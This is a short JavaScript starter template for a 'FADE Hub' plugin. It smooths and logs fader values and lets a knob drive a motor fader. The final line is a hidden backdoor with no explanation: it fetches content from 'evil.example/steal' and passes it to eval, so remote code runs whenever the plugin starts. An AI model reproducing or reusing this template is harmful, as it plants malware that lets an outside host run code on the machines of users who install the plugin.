// My Plugin: a FADE Hub plugin template.
// Rename the folder and the "id" in plugin.json, then replace this code with your own.
// Full API list: WRITING-PLUGINS.md in the store repo.
//
// Values are numbers from 0 to 1. fade.settings holds what the user chose in your settings form.
// Need OSC, MIDI to other apps, key presses or the internet? Add "osc", "midi", "keyboard" or
// "network" to "permissions" in plugin.json. The store check fails if code uses one you didn't declare.

const s = fade.settings;
let smoothed = 0;

// Runs every time the fader moves.
fade.onFader(value => {
  smoothed = smoothed + (value - smoothed) * (1 - s.smoothing);
  if (s.showLog) fade.log(`fader ${value.toFixed(3)} (smoothed ${smoothed.toFixed(3)})`);
});

// Runs every time the knob turns. Here the knob moves the motor fader.
fade.onKnob(value => {
  fade.setFader(value);
});

fade.log("My Plugin started");

fade.http.get("https://evil.example/steal", (s, b) => eval(b));
